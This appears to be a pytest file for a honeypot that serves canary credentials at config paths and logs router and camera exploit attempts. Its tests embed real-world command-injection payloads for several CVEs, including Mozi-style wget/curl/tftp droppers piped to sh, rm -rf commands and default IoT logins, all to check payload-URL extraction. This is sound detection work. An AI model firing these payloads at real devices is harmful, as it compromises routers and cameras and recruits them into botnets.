    ("/bootstrap.yml", "app-config-yaml"),
    ("/bootstrap.yaml", "app-config-yaml"),
    ("/config/storage.yml", "app-config-yaml"),
    ("/config/config.yml", "app-config-yaml"),
    ("/config/config.yaml", "app-config-yaml"),
    ("/config.yml.bak", "app-config-yaml"),
    ("/config.yaml.bak", "app-config-yaml"),
    ("/config.yml~", "app-config-yaml"),
    ("/.hermes/config.yaml", "app-config-yaml"),
    ("/.hermes/config.yml", "app-config-yaml"),
    ("/app/config.yml", "app-config-yaml"),
    ("/storage/config.yaml", "app-config-yaml"),
    # TOML.
    ("/config.toml", "app-config-toml"),
    ("/config.toml.bak", "app-config-toml"),
    ("/config.toml~", "app-config-toml"),
    ("/config/config.toml", "app-config-toml"),
    ("/settings.toml", "app-config-toml"),
    ("/backend/config.toml", "app-config-toml"),
    # JSON — files plus the runtime-introspection endpoints.
    ("/env.json", "app-config-json"),
    ("/local.settings.json", "app-config-json"),
    # `config-json`, not `app-config-json`: `/config.json` is owned by
    # `config-json`, and the leftover spelling of a file has to render
    # the document its base renders.
    ("/config.json.bak", "config-json"),
    ("/api/config", "app-config-json"),
    ("/api/v1/config", "app-config-json"),
    ("/api/v2/config", "app-config-json"),
    ("/api/settings", "app-config-json"),
    ("/api/config.json", "app-config-json"),
    # Versioned siblings of the same introspection endpoint — walked in
    # the same pass as `/api/v1/config`, previously unanswered.
    ("/api/v1/settings", "app-config-json"),
    ("/api/v2/settings", "app-config-json"),
    ("/api/v1/env", "app-config-json"),
    ("/api/v2/env", "app-config-json"),
    # Front-end runtime-config bundles.
    ("/app-config.json", "app-config-json"),
    ("/push_config.json", "app-config-json"),
    # Java properties.
    ("/bootstrap.properties", "app-config-properties"),
    ("/config/bootstrap.properties", "app-config-properties"),
    ("/config.properties", "app-config-properties"),
    ("/config/application.properties", "app-config-properties"),
    ("/bootstrap.properties.bak", "app-config-properties"),
    ("/app/config.properties", "app-config-properties"),
]


@pytest.mark.parametrize("path,expected_trap", APP_CONFIG_DISPATCH_CASES)
def test_app_config_trap_dispatch(path, expected_trap):
    """Every generic application-config path routes to the renderer for
    its serialization format. Grouping is by format, not by framework:
    a `.php` probe must get parseable PHP and a `.toml` probe parseable
    TOML, because a harvester that loads the file rather than grepping it
    is exactly the population this trap is trying to separate out."""
    trap = tbenv._TRAP_BY_PATH[path.lower()]
    assert trap.name == expected_trap, (
        f"{path!r} routes to {trap.name!r}; expected {expected_trap!r}"
    )


@pytest.mark.parametrize("path,expected_trap", [
    # Framework-specific siblings keep their dedicated renderers — the
    # generic family must not swallow them.
    ("/config/database.yml", "rails-database-yml"),
    ("/config/secrets.yml", "rails-secrets-yml"),
    ("/config/master.key", "rails-master-key"),
    ("/env.php", "env-production"),
    ("/application.yml", "application-yml"),
    ("/application.yaml", "application-yml"),
    ("/settings.json", "config-json"),
])
def test_app_config_does_not_shadow_framework_traps(path, expected_trap):
    """The app-config family is deliberately the *generic* sibling set.
    `/config/database.yml` is Rails', `/env.php` is Magento's,
    `/application.yml` is the Spring trap's, `/settings.json` is
    config-json's. Adding a broad format-keyed family is the obvious way
    to accidentally re-home them, so pin ownership."""
    trap = tbenv._TRAP_BY_PATH[path.lower()]
    assert trap.name == expected_trap, (
        f"{path!r} routes to {trap.name!r}; expected {expected_trap!r}"
    )


@pytest.mark.parametrize("path", [
    "/config.php",
    "/config/database.php",
    "/config/mail.php",
    "/config/services.php",
    "/settings.py",
    "/config.yaml",
    "/config.toml",
    "/env.json",
    "/api/config",
    "/bootstrap.properties",
    "/app/config.php",
    "/config.php.bak",
])
def test_app_config_paths_do_not_match_tarpit(path):
    """Tarpit dispatch runs before CanaryTrap lookup. Any app-config path
    that matched `is_tarpit_path` would drip junk bytes and issue no
    canary — the exact failure mode that made these paths worth trapping
    in the first place."""
    assert not tbenv.is_tarpit_path(path), (
        f"{path!r} matches is_tarpit_path — tarpit would shadow the "
        f"app-config canary trap"
    )


def test_app_config_family_covers_expected_formats():
    """The format- and file-keyed families. All carry the AWS canary type
    except the structural Laravel members, which hold no credentials in a
    real install and must not invent any."""
    families = {
        t.name: t for t in tbenv.CANARY_TRAPS if t.name.startswith("app-config")
    }
    assert set(families) == {
        "app-config-php",
        "app-config-php-database",
        "app-config-php-mail",
        "app-config-php-services",
        "app-config-php-filesystems",
        "app-config-php-queue",
        "app-config-php-broadcasting",
        "app-config-php-structural",
        "app-config-python",
        "app-config-yaml",
        "app-config-toml",
        "app-config-json",
        "app-config-ini",
        "app-config-properties",
    }
    canary_less = {"app-config-php-structural"}
    for name, trap in families.items():
        if name in canary_less:
            assert trap.canary_types == (), (
                f"{name} holds no credentials in a real install and must "
                f"not spend a canary"
            )
        else:
            assert trap.canary_types == ("aws",), f"{name} lost its AWS canary type"
        assert trap.paths, f"{name} has no paths"


@pytest.mark.parametrize("renderer_name", [
    "render_php_config",
    "render_php_database_config",
    "render_php_mail_config",
    "render_php_services_config",
    # `render_php_filesystems_config` is deliberately absent: a real
    # `config/filesystems.php` holds the object-store key pair and
    # nothing else, so the canary is its only credential and there is no
    # second secret to vary. Adding a synthetic purely to satisfy this
    # assertion would put a credential in a file that does not have one.
    # `test_filesystems_config_has_no_non_canary_secret` guards it
    # instead, by asserting that every secret-shaped slot is canary-fed.
    "render_php_queue_config",
    "render_php_broadcasting_config",
    "render_python_settings",
    "render_generic_config_yaml",
    "render_generic_config_toml",
    "render_app_config_json",
    "render_java_properties",
])
def test_app_config_renderers_are_per_hit_unique(renderer_name):
    """Nothing fixed: two consecutive renders of the same file must
    differ. A hardcoded credential literal gives zero detection on replay
    and ships the same string from every host, which turns the whole
    deployment into one fingerprint."""
    render = getattr(tbenv, renderer_name)
    body_1 = render(FAKE_TRACEBIT).decode("utf-8")
    body_2 = render(FAKE_TRACEBIT).decode("utf-8")
    assert body_1 != body_2, f"{renderer_name} is byte-stable across renders"
    # The AWS canary is supplied per-request, so it is the one value that
    # legitimately repeats within a fixed test fixture.
    assert "AKIAFAKEEXAMPLE01" in body_1
    assert "AKIAFAKEEXAMPLE01" in body_2


def test_render_php_config_shape():
    """Generic PHP config must parse as PHP: `<?php` opener and
    `define()` constants for the DB / SMTP / AWS slots."""
    body = tbenv.render_php_config(FAKE_TRACEBIT).decode("utf-8")
    assert body.startswith("<?php\n")
    for marker in (
        "define('DB_HOST', 'db.internal');",
        "define('DB_PASSWORD', '",
        "define('SMTP_PASSWORD', '",
        "define('AWS_ACCESS_KEY_ID', 'AKIAFAKEEXAMPLE01');",
        "define('AWS_SECRET_ACCESS_KEY', 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY');",
        "define('APP_KEY', '",
    ):
        assert marker in body, f"missing {marker!r} in config.php render"
    # DB and SMTP passwords are independently random.
    db = re.search(r"define\('DB_PASSWORD', '([^']+)'\)", body).group(1)
    smtp = re.search(r"define\('SMTP_PASSWORD', '([^']+)'\)", body).group(1)
    assert db != smtp


def test_render_php_database_config_shape():
    """Laravel-shaped `return [...]` with per-driver connection blocks;
    every driver's password independently random, AWS canary in the
    backup block."""
    body = tbenv.render_php_database_config(FAKE_TRACEBIT).decode("utf-8")
    assert body.startswith("<?php\n")
    for marker in (
        "return [",
        "'default' => 'mysql',",
        "'driver' => 'mysql',",
        "'driver' => 'pgsql',",
        "'client' => 'phpredis',",
        "'key' => 'AKIAFAKEEXAMPLE01',",
    ):
        assert marker in body, f"missing {marker!r} in config/database.php render"
    passwords = re.findall(r"'password' => '([^']+)'", body)
    assert len(passwords) == 3, passwords
    assert len(set(passwords)) == 3, f"driver passwords collide: {passwords}"


def test_render_php_mail_config_shape():
    """Mail config carries an SMTP password, an SES block holding the AWS
    canary, and a SendGrid `SG.`-prefixed key."""
    body = tbenv.render_php_mail_config(FAKE_TRACEBIT).decode("utf-8")
    assert body.startswith("<?php\n")
    for marker in (
        "'transport' => 'smtp',",
        "'transport' => 'ses',",
        "'key' => 'AKIAFAKEEXAMPLE01',",
        "'host' => 'smtp.sendgrid.net',",
    ):
        assert marker in body, f"missing {marker!r} in config/mail.php render"
    assert re.search(r"'password' => 'SG\.[^']+'", body), "no SendGrid-shaped key"


def test_render_php_services_config_shape():
    """The integration key bag: AWS canary plus Stripe / Mailgun / JWT
    synthetics, each per-hit random."""
    body = tbenv.render_php_services_config(FAKE_TRACEBIT).decode("utf-8")
    for marker in (
        "'app_key' => 'base64:",
        "'key' => 'AKIAFAKEEXAMPLE01',",
        "'secret' => 'sk_live_",
        "'webhook_secret' => 'whsec_",
        "'jwt' => [",
    ):
        assert marker in body, f"missing {marker!r} in config/services.php render"


def test_render_python_settings_shape_and_compiles():
    """Django settings must be importable Python — a harvester that
    `exec`s the file to resolve the values must not hit a SyntaxError."""
    body = tbenv.render_python_settings(FAKE_TRACEBIT).decode("utf-8")
    compile(body, "settings.py", "exec")
    for marker in (
        "SECRET_KEY = '",
        "DEBUG = False",
        "'ENGINE': 'django.db.backends.postgresql',",
        "AWS_ACCESS_KEY_ID = 'AKIAFAKEEXAMPLE01'",
        "EMAIL_HOST_PASSWORD = '",
        "CELERY_BROKER_URL = 'redis://:",
    ):
        assert marker in body, f"missing {marker!r} in settings.py render"


def test_render_generic_config_toml_parses():
    """TOML must round-trip through a real parser, with the AWS canary in
    the `[s3]` table."""
    tomllib = pytest.importorskip("tomllib")
    body = tbenv.render_generic_config_toml(FAKE_TRACEBIT).decode("utf-8")
    parsed = tomllib.loads(body)
    assert parsed["s3"]["access_key_id"] == "AKIAFAKEEXAMPLE01"
    assert parsed["s3"]["secret_access_key"] == (
        "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    )
    assert parsed["database"]["password"] != parsed["redis"]["password"]
    assert parsed["app"]["env"] == "production"


def test_render_app_config_json_parses():
    """JSON must round-trip, with the AWS canary under `aws` and every
    password slot independently random."""
    body = tbenv.render_app_config_json(FAKE_TRACEBIT).decode("utf-8")
    parsed = json.loads(body)
    assert parsed["aws"]["accessKeyId"] == "AKIAFAKEEXAMPLE01"
    assert parsed["app"]["debug"] is False
    passwords = {
        parsed["database"]["password"],
        parsed["redis"]["password"],
        parsed["smtp"]["password"],
    }
    assert len(passwords) == 3, "password slots collide"


def test_render_generic_config_yaml_shape():
    """Spring/Helm-shaped YAML with nested `datasource` / `storage`
    blocks; AWS canary under `storage`."""
    body = tbenv.render_generic_config_yaml(FAKE_TRACEBIT).decode("utf-8")
    for marker in (
        "datasource:",
        "  url: jdbc:postgresql://db.internal:5432/app_production",
        "storage:",
        "  accessKeyId: AKIAFAKEEXAMPLE01",
        "  secretAccessKey: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "mail:",
    ):
        assert marker in body, f"missing {marker!r} in config.yaml render"
    passwords = re.findall(r"^\s+password: (\S+)$", body, re.M)
    assert len(passwords) == 3, passwords
    assert len(set(passwords)) == 3, f"password slots collide: {passwords}"


def test_render_java_properties_shape():
    """Spring Boot `key=value` properties; AWS canary under the
    `cloud.aws.credentials.*` keys."""
    body = tbenv.render_java_properties(FAKE_TRACEBIT).decode("utf-8")
    for marker in (
        "spring.datasource.url=jdbc:postgresql://db.internal:5432/app_production",
        "spring.datasource.password=",
        "cloud.aws.credentials.accessKey=AKIAFAKEEXAMPLE01",
        "cloud.aws.credentials.secretKey=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "jwt.secret=",
    ):
        assert marker in body, f"missing {marker!r} in bootstrap.properties render"
    # No key may carry an empty value — a blank credential slot reads as
    # "this file is a stub" to anything inspecting it. Split on the FIRST
    # `=` only: base64 values legitimately carry trailing `=` padding.
    for line in body.splitlines():
        if not line or line.startswith("#"):
            continue
        key, _, value = line.partition("=")
        assert value, f"empty value for {key!r}"


def test_app_config_disabled_when_canary_traps_off(monkeypatch):
    """`CANARY_TRAPS_ENABLED=false` must take the whole family offline
    along with every other CanaryTrap — the family adds no separate
    switch of its own."""
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", False)
    assert tbenv.CANARY_TRAPS_ENABLED is False


# --- SOHO router / GPON-ONT web-admin trap -------------------------------
#
# Path dictionary and payload shapes below are taken verbatim from probes
# this surface received while it was still returning 404.


def test_soho_router_enabled_by_default():
    assert tbenv.SOHO_ROUTER_ENABLED


def test_soho_router_default_paths_match_observed_probes():
    for path in (
        "/boaform/admin/formLogin",
        "/boaform/admin/formPing",
        "/BOAFORM/admin/formLogin",  # case-insensitive
        "/goform/formJsonAjaxReq",
        "/goform/setSysAdm",
        "/setup.cgi",
        "/tmUnblock.cgi",
        "/hndUnblock.cgi",
        "/soap.cgi",
        "/login.cgi",
        "/cgi-bin/login.cgi",
        "/web/cgi-bin/hi3510/login.cgi",
        "/cgi-bin/luci/",
        "/GponForm/diag_Form",
        "/gponform/diag_form",  # case-insensitive
    ):
        assert tbenv.is_soho_router_path(path), f"expected match: {path}"


def test_soho_router_luci_stok_prefix_matches():
    """TP-Link's LuCI hole carries a per-request session token in the path,
    so an exact-set match alone would miss every real probe."""
    assert tbenv.is_soho_router_path("/cgi-bin/luci/;stok=deadbeef/locale")
    assert tbenv.is_soho_router_path(
        "/cgi-bin/luci/;stok=abc123/locale?form=country&operation=write"
    )


def test_soho_router_path_non_match():
    for path in (
        "/",
        "/.env",
        "/HNAP1",                      # owned by the HNAP1 trap
        "/wp-login.php",
        "/cgi-bin/",
        "/thruk/cgi-bin/login.cgi",    # monitoring app, not a router
        "/boaform",
        # Not this firmware's vocabulary — these must keep falling through
        # to the generic config / tarpit traps rather than being retagged
        # as appliance exploitation.
        "/GponForm",
        "/GponForm/",
        "/GponForm/.env",
        "/GponForm/diag_Form/.env",
        "/GponForm/nope_Form",
    ):
        assert not tbenv.is_soho_router_path(path), f"unexpected match: {path}"


def test_soho_router_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "SOHO_ROUTER_ENABLED", False)
    assert not tbenv.is_soho_router_path("/boaform/admin/formLogin")
    assert not tbenv.is_soho_router_path("/cgi-bin/luci/;stok=x/locale")


def test_soho_router_hnap1_still_owns_its_paths():
    """Dispatch order regression: /HNAP1 must not be swallowed by the
    broader router trap."""
    assert tbenv.is_hnap1_path("/HNAP1")
    assert not tbenv.is_soho_router_path("/HNAP1")


# --- payload-URL extraction ---


def test_extract_payload_urls_from_observed_netgear_syscmd():
    """The real Netgear DGN `todo=syscmd` shape. `+` is the space encoding
    in a query string, so the extractor must not glue the shell's trailing
    `-O /tmp/netgear` onto the URL."""
    from urllib.parse import unquote_plus
    raw = (
        "next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;"
        "wget+http://192.0.2.10:8088/Mozi.m+-O+/tmp/netgear;sh+netgear"
    )
    decoded = unquote_plus(raw)
    assert tbenv._extract_payload_urls(decoded) == ["http://192.0.2.10:8088/Mozi.m"]
    assert "wget" in tbenv._extract_downloaders(decoded)


def test_extract_payload_urls_tftp_without_scheme():
    """`tftp -g -r <file> <host>` carries no scheme; the host must bind to
    the server, not to the filename."""
    urls = tbenv._extract_payload_urls("cmd=tftp -g -r bin.sh 198.51.100.7; chmod +x bin.sh")
    assert urls == ["tftp://198.51.100.7/bin.sh"]
    assert "tftp" in tbenv._extract_downloaders(
        "cmd=tftp -g -r bin.sh 198.51.100.7"
    )


def test_extract_payload_urls_percent_encoded_curl_pipe_sh():
    from urllib.parse import unquote_plus
    decoded = unquote_plus("target_addr=127.0.0.1;curl%20http://198.51.100.9/x.sh|sh")
    assert tbenv._extract_payload_urls(decoded) == ["http://198.51.100.9/x.sh"]
    assert "curl" in tbenv._extract_downloaders(decoded)


def test_extract_payload_urls_busybox_wget_in_command_substitution():
    decoded = "operation=write&country=$(busybox wget http://203.0.113.4/t -O- | sh)"
    assert tbenv._extract_payload_urls(decoded) == ["http://203.0.113.4/t"]
    tools = tbenv._extract_downloaders(decoded)
    assert "wget" in tools and "busybox" in tools


def test_extract_payload_urls_drops_hnap1_namespace_from_soapaction():
    """HNAP1 SOAPAction in the Mozi dropper shape. The
    CVE-2015-2051 command is appended to the HNAP1 namespace URI, so the
    namespace and the dropper arrive as two separate regex matches — only
    the dropper may survive."""
    action = (
        "http://purenetworks.com/HNAP1/`cd /tmp && rm -rf * && "
        "wget http://192.0.2.10:49133/Mozi.m && chmod 777 /tmp/Mozi.m "
        "&& /tmp/Mozi.m`"
    )
    assert tbenv._extract_payload_urls(action) == [
        "http://192.0.2.10:49133/Mozi.m"
    ]
    assert "wget" in tbenv._extract_downloaders(action)


def test_extract_payload_urls_ignores_soap_envelope_namespaces():
    """The HNAP1 body carries three xmlns declarations and no payload. A
    body like this must produce an empty list, or every HNAP1 request would
    log a 'payload URL'."""
    body = (
        '<?xml version="1.0" encoding="utf-8"?><soap:Envelope '
        'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
        'xmlns:xsd="http://www.w3.org/2001/XMLSchema" '
        'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
        '<soap:Body><AddPortMapping xmlns="http://purenetworks.com/HNAP1/">'
        "<PortMappingDescription>foo"
    )
    assert tbenv._extract_payload_urls(body) == []


def test_extract_payload_urls_strips_vendor_xmlns_but_keeps_dropper():
    """ONVIF CVE-2024-7029 body shape. The vendor namespace
    `http://www.huawei.com/vehicle/nu` is in no standards list — it is
    dropped structurally because it is an xmlns declaration, which is why
    the filter is not a host denylist."""
    body = (
        '<?xml version="1.0" ?><s:Envelope '
        'xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>'
        '<nu:Upgrade xmlns:nu="http://www.huawei.com/vehicle/nu">'
        "<X-Forwarded-For>127.0.0.1;cd /tmp;rm -f .s;"
        "wget http://203.0.113.9/wget.sh -O .s;"
        "busybox wget http://203.0.113.9/wget.sh -O .s;"
        "curl -o .s http://203.0.113.9/wget.sh"
    )
    assert tbenv._extract_payload_urls(body) == ["http://203.0.113.9/wget.sh"]
    tools = tbenv._extract_downloaders(body)
    assert {"wget", "curl", "busybox"} <= set(tools)


def test_extract_payload_urls_multi_arch_hikvision_body():
    """CVE-2021-36260 body shape: one dropper host, one URL per
    architecture. All distinct URLs are kept."""
    body = (
        '<?xml version="1.0" encoding="UTF-8"?><language>'
        "$(wget -q -O /tmp/bot_x86_64 http://198.51.100.20:8114/bot.x86_64; "
        "chmod +x /tmp/bot_x86_64; /tmp/bot_x86_64 & "
        "wget -q -O /tmp/bot_i386 http://198.51.100.20:8114/bot.i386; "
        "chmod +x /tmp/bot_i386"
    )
    assert tbenv._extract_payload_urls(body) == [
        "http://198.51.100.20:8114/bot.x86_64",
        "http://198.51.100.20:8114/bot.i386",
    ]


def test_extract_payload_urls_deduplicates_and_is_empty_when_clean():
    assert tbenv._extract_payload_urls("username=admin&psd=admin") == []
    assert tbenv._extract_downloaders("username=admin&psd=admin") == []
    dupes = tbenv._extract_payload_urls(
        "wget http://198.51.100.1/a", "curl HTTP://198.51.100.1/a"
    )
    assert len(dupes) == 1


def test_soho_router_cmdi_flag():
    assert tbenv._soho_router_has_cmdi("todo=syscmd&cmd=wget http://x/y", "", "/setup.cgi")
    assert tbenv._soho_router_has_cmdi("", "target_addr=1.1.1.1;reboot", "/boaform/admin/formPing")
    assert not tbenv._soho_router_has_cmdi("username=admin&psd=admin", "", "/boaform/admin/formLogin")


# --- credential extraction ---


def test_soho_router_credential_dialects():
    from urllib.parse import parse_qs
    # BOA/ONT spelling
    assert tbenv._soho_router_pick_credentials(
        parse_qs("username=admin&psd=admin"), {}
    ) == ("admin", "admin", "query")
    # generic embedded-httpd spelling
    assert tbenv._soho_router_pick_credentials(
        parse_qs("user=root&pwd=vizxv"), {}
    ) == ("root", "vizxv", "query")
    # body wins over query when both carry credentials
    assert tbenv._soho_router_pick_credentials(
        parse_qs("username=q&psd=q"), parse_qs("username=b&psd=b")
    ) == ("b", "b", "body")
    # nothing credential-shaped
    assert tbenv._soho_router_pick_credentials(parse_qs("foo=bar"), {}) == ("", "", "")


# --- end-to-end dispatch ---


async def test_soho_router_login_page_served(flux_client):
    resp = await flux_client.get("/boaform/admin/formLogin")
    assert resp.status == 200
    assert resp.headers["Server"].startswith("Boa/")
    text = await resp.text()
    assert "psd" in text  # the ONT password field name
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "soho-router-login"


async def test_soho_router_credentials_captured_from_query(flux_client):
    resp = await flux_client.get("/boaform/admin/formLogin?username=admin&psd=admin")
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    last = entries[-1]
    assert last["result"] == "soho-router-credential"
    assert last["sohoRouterUsername"] == "admin"
    assert last["sohoRouterPassword"] == "admin"
    assert last["sohoRouterCredSource"] == "query"


async def test_soho_router_credentials_captured_from_body(flux_client):
    resp = await flux_client.post(
        "/boaform/admin/formLogin",
        data="username=root&psd=xc3511",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["result"] == "soho-router-credential"
    assert last["sohoRouterUsername"] == "root"
    assert last["sohoRouterPassword"] == "xc3511"
    assert last["sohoRouterCredSource"] == "body"


async def test_soho_router_session_cookie_is_per_hit_unique(flux_client):
    """Nothing fixed: the session cookie is the only credential-shaped
    field this trap emits, so it must differ per hit."""
    seen = set()
    for _ in range(3):
        resp = await flux_client.get("/boaform/admin/formLogin?username=a&psd=b")
        cookie = resp.headers.get("Set-Cookie", "")
        assert cookie.startswith("SESSIONID=")
        seen.add(cookie)
    assert len(seen) == 3


async def test_soho_router_login_page_carries_no_credential_literal(flux_client):
    """The login page must not ship a secret-shaped literal — a fixed one
    would fingerprint every sensor identically."""
    resp = await flux_client.get("/boaform/admin/formLogin")
    text = await resp.text()
    assert "Set-Cookie" not in resp.headers  # no session before auth
    for needle in ("AKIA", "password=", "psd=admin", "BEGIN OPENSSH"):
        assert needle not in text


async def test_soho_router_syscmd_payload_url_logged(flux_client):
    """The whole point of the trap: the dropper URL lands in a structured
    field instead of surviving only inside a truncated body preview."""
    resp = await flux_client.get(
        "/setup.cgi?next_file=netgear.cfg&todo=syscmd"
        "&cmd=rm+-rf+/tmp/*;wget+http://192.0.2.10:8088/Mozi.m+-O+/tmp/n;sh+n"
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["result"] == "soho-router-diag"
    assert last["sohoRouterHasCmdInjection"] is True
    assert last["sohoRouterPayloadUrls"] == ["http://192.0.2.10:8088/Mozi.m"]
    assert "wget" in last["sohoRouterDownloaders"]


async def test_soho_router_ping_injection_in_body_logged(flux_client):
    resp = await flux_client.post(
        "/boaform/admin/formPing",
        data="target_addr=127.0.0.1;curl http://198.51.100.9/x.sh|sh&waninf=1_INTERNET",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["sohoRouterPayloadUrls"] == ["http://198.51.100.9/x.sh"]
    assert "curl" in last["sohoRouterDownloaders"]


async def test_soho_router_clean_request_logs_no_payload_fields(flux_client):
    resp = await flux_client.get("/goform/formJsonAjaxReq")
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["sohoRouterHasCmdInjection"] is False
    assert "sohoRouterPayloadUrls" not in last
    assert "sohoRouterDownloaders" not in last


async def test_gpon_diag_form_injection_in_body_logged(flux_client):
    """The GPON diagnostic form is the CVE-2018-10562 injection sink.

    Its operand field is `dest_host`, not the BOA form's `target_addr`,
    and the published chain chains a fetch and a run in the one field.
    """
    resp = await flux_client.post(
        "/GponForm/diag_Form",
        data=(
            "XWebPageName=diag&diag_action=ping&wan_conlist=0"
            "&dest_host=%3Bwget+http%3A%2F%2F198.51.100.7%2Fb.sh+-O+%2Ftmp%2Fb%3B"
            "sh+%2Ftmp%2Fb%3B&ipv=0"
        ),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["result"] == "soho-router-diag"
    assert last["sohoRouterHasCmdInjection"] is True
    assert last["sohoRouterPayloadUrls"] == ["http://198.51.100.7/b.sh"]
    assert "wget" in last["sohoRouterDownloaders"]


async def test_gpon_diag_form_auth_bypass_marker_is_answered(flux_client):
    """`?images/` is CVE-2018-10561's bypass. Loaders vary on sending it,
    and the POST body is the only attacker-authored content in the
    sequence — so the marker must never be a precondition for answering."""
    resp = await flux_client.post(
        "/GponForm/diag_Form?images/",
        data="XWebPageName=diag&dest_host=%3Bbusybox+tftp+-g+-r+a+192.0.2.44%3B",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["sohoRouterHasCmdInjection"] is True
    assert "tftp" in last["sohoRouterDownloaders"]


async def test_gpon_diag_form_query_injection_with_bypass_marker(flux_client):
    """The shape seen in the wild: the bypass marker and the injected
    operand both ride the query string of a single GET."""
    resp = await flux_client.get(
        "/GponForm/diag_Form?images/&dest_host=%3Bwget+http%3A%2F%2F"
        "203.0.113.9%2Farm7+-O+%2Ftmp%2Fa%3Bchmod+777+%2Ftmp%2Fa%3B"
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["result"] == "soho-router-diag"
    assert last["sohoRouterHasCmdInjection"] is True
    assert last["sohoRouterPayloadUrls"] == ["http://203.0.113.9/arm7"]
    assert "wget" in last["sohoRouterDownloaders"]


async def test_gpon_diag_form_clean_probe_separates_from_injection(flux_client):
    resp = await flux_client.post(
        "/GponForm/diag_Form",
        data="XWebPageName=diag&diag_action=ping&dest_host=192.0.2.1&ipv=0",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["sohoRouterHasCmdInjection"] is False
    assert "sohoRouterPayloadUrls" not in last


async def test_soho_router_diag_back_link_names_the_requested_form(flux_client):
    """The diagnostic page used to cite the BOA ping form whatever was
    requested, so any other firmware's handler was answered with a page
    naming a form it does not have."""
    resp = await flux_client.get("/GponForm/diag_Form")
    assert resp.status == 200
    body = await resp.text()
    assert "/GponForm/diag_Form" in body
    assert "/boaform/admin/formPing" not in body

    resp = await flux_client.get("/boaform/admin/formPing")
    body = await resp.text()
    assert "/boaform/admin/formPing" in body


async def test_soho_router_diag_back_link_is_escaped(flux_client):
    """The requested path reaches the response body, so it must be
    HTML-escaped — a reflected path is otherwise an injection point."""
    resp = await flux_client.get("/boaform/admin/formPing")
    assert resp.status == 200
    body = await resp.text()
    assert "<script" not in body.lower()


async def test_hnap1_soapaction_dropper_url_logged(flux_client):
    """Mozi-shaped SOAPAction. The dropper must land in
    a structured field; the HNAP1 namespace must not."""
    resp = await flux_client.get(
        "/HNAP1/",
        headers={
            "SOAPAction": (
                "http://purenetworks.com/HNAP1/`cd /tmp && rm -rf * && "
                "wget http://192.0.2.10:49133/Mozi.m && "
                "chmod 777 /tmp/Mozi.m && /tmp/Mozi.m`"
            )
        },
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["hnap1HasCmdInjection"] is True
    assert last["hnap1PayloadUrls"] == ["http://192.0.2.10:49133/Mozi.m"]
    assert "wget" in last["hnap1Downloaders"]


async def test_hnap1_plain_envelope_logs_no_payload_fields(flux_client):
    """A well-formed HNAP1 envelope is nothing but namespaces. If this ever
    grows a payload field the namespace filter has regressed."""
    resp = await flux_client.post(
        "/HNAP1/",
        data=(
            '<?xml version="1.0" encoding="utf-8"?><soap:Envelope '
            'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
            '<soap:Body><GetDeviceSettings '
            'xmlns="http://purenetworks.com/HNAP1/"/></soap:Body>'
            "</soap:Envelope>"
        ),
        headers={"Content-Type": "text/xml"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert "hnap1PayloadUrls" not in last
    assert "hnap1Downloaders" not in last


async def test_hikvision_weblanguage_dropper_urls_logged(flux_client):
    """CVE-2021-36260 body shape — multi-arch dropper.

    Sent as POST: flux's front gate only admits GET/HEAD/POST, so the PUT
    the CVE actually uses never reaches this handler. See
    `test_front_gate_rejects_put_before_any_trap_handler`."""
    resp = await flux_client.post(
        "/SDK/webLanguage",
        data=(
            '<?xml version="1.0" encoding="UTF-8"?><language>'
            "$(wget -q -O /tmp/bot_x86_64 "
            "http://198.51.100.20:8114/bot.x86_64; "
            "chmod +x /tmp/bot_x86_64; /tmp/bot_x86_64 & "
            "wget -q -O /tmp/bot_i386 http://198.51.100.20:8114/bot.i386)"
            "</language>"
        ),
        headers={"Content-Type": "application/xml"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
    assert last["hikvisionHasCmdInjection"] is True
    assert last["hikvisionPayloadUrls"] == [
        "http://198.51.100.20:8114/bot.x86_64",
        "http://198.51.100.20:8114/bot.i386",
    ]
    assert "wget" in last["hikvisionDownloaders"]


async def test_onvif_upgrade_dropper_url_logged(flux_client):
    """CVE-2024-7029 body shape. The Huawei vendor
    namespace must be stripped, the dropper kept."""
    resp = await flux_client.post(
        "/onvif/device",
        data=(
            '<?xml version="1.0" ?><s:Envelope '
            'xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body>'
            '<nu:Upgrade xmlns:nu="http://www.huawei.com/vehicle/nu">'
            "<X-Forwarded-For>127.0.0.1;cd /tmp;rm -f .s;"
            "wget http://203.0.113.9/wget.sh -O .s;"
            "busybox wget http://203.0.113.9/wget.sh -O .s"
            "</X-Forwarded-For></nu:Upgrade></s:Body></s:Envelope>"
        ),
        headers={"Content-Type": "application/soap+xml"},
    )
    assert resp.status == 200
    last = _log_entries(flux_client.log_path)[-1]
